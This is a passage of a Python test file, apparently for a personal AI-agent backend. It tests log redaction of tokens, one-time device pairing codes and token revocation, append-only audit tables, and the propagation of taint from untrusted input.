    assert "object-src 'none'" in res.headers["Content-Security-Policy"]
    assert "base-uri 'none'" in res.headers["Content-Security-Policy"]
    assert "no-store" in res.headers["Cache-Control"]


# =========================================================================
# H10: Token Redaction in Logs (401 and 500 Paths)
# =========================================================================

def test_h10_logging_filter_redacts_tokens_on_error_paths(caplog, monkeypatch):
    """Logging filter redacts X-Saha-Owner header and token-shaped strings on 401 and 500 error paths."""
    # Ensure root and api loggers have the redacting filter attached to caplog handler
    filt = TokenRedactingLoggingFilter()
    caplog.handler.addFilter(filt)
    logging.getLogger().addFilter(filt)
    logging.getLogger("saha.api").addFilter(filt)

    sensitive_token = "saha-personal-secret-test-token-999888777666555444"
    monkeypatch.setenv("SAHA_MODE", "personal")
    monkeypatch.setenv("SAHA_PERSONAL_TOKEN_HASH", "0" * 64)
    monkeypatch.setenv("SAHA_SECRET_KEY", VALID_FERNET_KEY)

    client = TestClient(app)

    # 1. 401 Unauthorized error path
    with caplog.at_level(logging.INFO):
        res_401 = client.get("/tasks", headers={"X-Saha-Owner": sensitive_token})
    assert res_401.status_code == 401
    assert sensitive_token not in res_401.text
    assert sensitive_token not in caplog.text

    # 2. 500 Misconfiguration error path
    monkeypatch.delenv("SAHA_PERSONAL_TOKEN_HASH", raising=False)
    with caplog.at_level(logging.INFO):
        res_500 = client.get("/tasks", headers={"X-Saha-Owner": sensitive_token})
    assert res_500.status_code == 500
    assert sensitive_token not in res_500.text
    assert sensitive_token not in caplog.text


# =========================================================================
# H11: Token Management & One-Time 5-Minute Pairing Codes
# =========================================================================

def test_h11_device_token_lifecycle_and_pairing_code(tmp_path, monkeypatch):
    """Verify device listing, token rotation, revocation, and single-use 5-minute pairing code."""
    db_file = tmp_path / "devices.db"
    init_db(str(db_file))

    primary_token = "saha-personal-primary-token-abcdef1234567890"
    owner_id = hash_owner_token(primary_token)

    with get_db(str(db_file)) as conn:
        conn.execute(
            "INSERT INTO owner_tokens (token_hash, owner_id, status, created_at, device_name, is_primary) VALUES (?, ?, 'active', '2026-01-01T00:00:00', 'Primary Token', 1)",
            (owner_id, owner_id),
        )

    monkeypatch.setenv("SAHA_MODE", "personal")
    monkeypatch.setenv("SAHA_PERSONAL_TOKEN_HASH", owner_id)
    monkeypatch.setenv("SAHA_SECRET_KEY", VALID_FERNET_KEY)
    monkeypatch.setenv("SAHA_DB_PATH", str(db_file))

    client = TestClient(app)
    headers = {"X-Saha-Owner": primary_token}

    # 1. Create a 5-minute one-time pairing code
    code_res = client.post("/owner/pairing/generate", headers=headers)
    assert code_res.status_code == 200
    code = code_res.json()["pairing_code"]
    assert code.startswith("saha-") and len(code) >= 12

    # 2. Redeem pairing code -> returns brand new device token
    redeem_res = client.post("/owner/pairing/redeem", json={"pairing_code": code, "device_name": "Companion iPad"})
    assert redeem_res.status_code == 200
    device_token = redeem_res.json()["device_token"]
    assert device_token.startswith("saha-device-")

    # 3. Single-use: attempting to redeem the exact same code again fails
    redeem_again = client.post("/owner/pairing/redeem", json={"pairing_code": code, "device_name": "Hacker Phone"})
    assert redeem_again.status_code == 400

    # 4. List devices -> shows primary and Companion iPad
    dev_res = client.get("/owner/devices", headers=headers)
    assert dev_res.status_code == 200
    devices = dev_res.json()["devices"]
    assert len(devices) >= 2
    names = [d["device_name"] for d in devices]
    assert "Companion iPad" in names

    # 5. Revoke Companion iPad
    companion_hash = hash_owner_token(device_token)
    rev_res = client.post("/owner/devices/revoke", json={"token_hash": companion_hash}, headers=headers)
    assert rev_res.status_code == 200

    # 6. Revoked device token now receives 401
    rev_call = client.get("/tasks", headers={"X-Saha-Owner": device_token})
    assert rev_call.status_code == 401


# =========================================================================
# H12: Immutability Triggers on Audit & Taint Provenance Round-Trip
# =========================================================================

def test_h12_audit_events_immutable_triggers(tmp_path):
    """SQLite triggers prevent UPDATE and DELETE on audit_events (immutability guarantee)."""
    db_file = tmp_path / "audit_immutability.db"
    init_db(str(db_file))

    log_audit_event(
        owner_id="owner_audit_immutability",
        connector="notes",
        tool="create_note",
        level="write_approve",
        args_hash="hash_123",
        status="executed",
        db_path=str(db_file),
    )

    with get_db(str(db_file)) as conn:
        row = conn.execute("SELECT id FROM audit_events LIMIT 1").fetchone()
        row_id = row["id"]

        # Attempting UPDATE raises IntegrityError
        with pytest.raises(sqlite3.IntegrityError, match="audit_events is append-only"):
            conn.execute("UPDATE audit_events SET status = 'tampered' WHERE id = ?", (row_id,))

        # Attempting DELETE raises IntegrityError
        with pytest.raises(sqlite3.IntegrityError, match="audit_events is append-only"):
            conn.execute("DELETE FROM audit_events WHERE id = ?", (row_id,))


def test_h12_taint_provenance_round_trip(tmp_path, monkeypatch):
    """Taint provenance: note created by tainted task carries tainted_source; reading it taints the reader task."""
    db_file = tmp_path / "taint_prov.db"
    vault_dir = tmp_path / "vault"
    init_db(str(db_file))

    monkeypatch.setenv("SAHA_DB_PATH", str(db_file))
    monkeypatch.setenv("SAHA_VAULT_ROOT", str(vault_dir))

    from backend.connectors.notes import execute_create_note, execute_read_note, CreateNoteArgs, ReadNoteArgs

    # 1. Create a tainted task
    task_1 = Ledger.create_task("Tainted Ingest Task", owner_id="owner_taint", db_path=str(db_file))
    mark_task_tainted(task_1.id, reason="Untrusted external input", db_path=str(db_file))
    assert is_task_tainted(task_1.id, db_path=str(db_file)) is True

    # 2. Tainted task creates a note
    create_args = CreateNoteArgs(title="Scraped Summary", content="Summary of external untrusted website")
    create_res = execute_create_note(
        create_args,
        credentials={"owner_id": "owner_taint", "task_id": task_1.id, "db_path": str(db_file), "is_tainted": True},
    )
    assert create_res["tainted_source"] is True

    # 3. Create a clean, untainted task 2
    task_2 = Ledger.create_task("Clean Reporting Task", owner_id="owner_taint", db_path=str(db_file))
    assert is_task_tainted(task_2.id, db_path=str(db_file)) is False

    # 4. Clean task reads the tainted note -> Task 2 becomes tainted!
    read_args = ReadNoteArgs(title="Scraped Summary")
    read_res = execute_read_note(
        read_args,
        credentials={"owner_id": "owner_taint", "task_id": task_2.id, "db_path": str(db_file)},
    )
    assert read_res["tainted_source"] is True
    assert is_task_tainted(task_2.id, db_path=str(db_file)) is True
